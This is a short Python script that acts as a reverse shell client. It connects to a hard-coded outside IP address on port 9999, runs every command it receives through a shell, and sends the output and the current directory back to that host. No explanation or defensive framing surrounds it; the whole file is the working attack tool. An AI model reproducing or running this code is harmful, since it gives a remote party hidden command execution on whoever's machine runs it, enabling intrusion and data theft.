import socket
import os
import subprocess

port = 9999 
# host = "44.203.219.159"
host = "54.164.53.85"

sock = socket.socket()
sock.connect((host,port))

while True:
    data = sock.recv(1024)
    if data[0:2].decode("utf-8") == "cd":
        os.chdir(data[3:].decode("utf-8"))
    
    if len(data.decode("utf-8")) > 0:
        command = data[:].decode("utf-8")
        cmd = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE, stdin=subprocess.PIPE, stderr=subprocess.PIPE) # The output is stored in cmd.stdout as a byte stream.
        output_byte = cmd.stdout.read() + cmd.stderr.read()
        output_str  = str(output_byte,"utf-8") # str(byte,"utf-8") & byte.decode("utf-8")
        cur_workdir = os.getcwd() + " - "
        sock.send(str.encode(output_str+cur_workdir))

    print(output_str)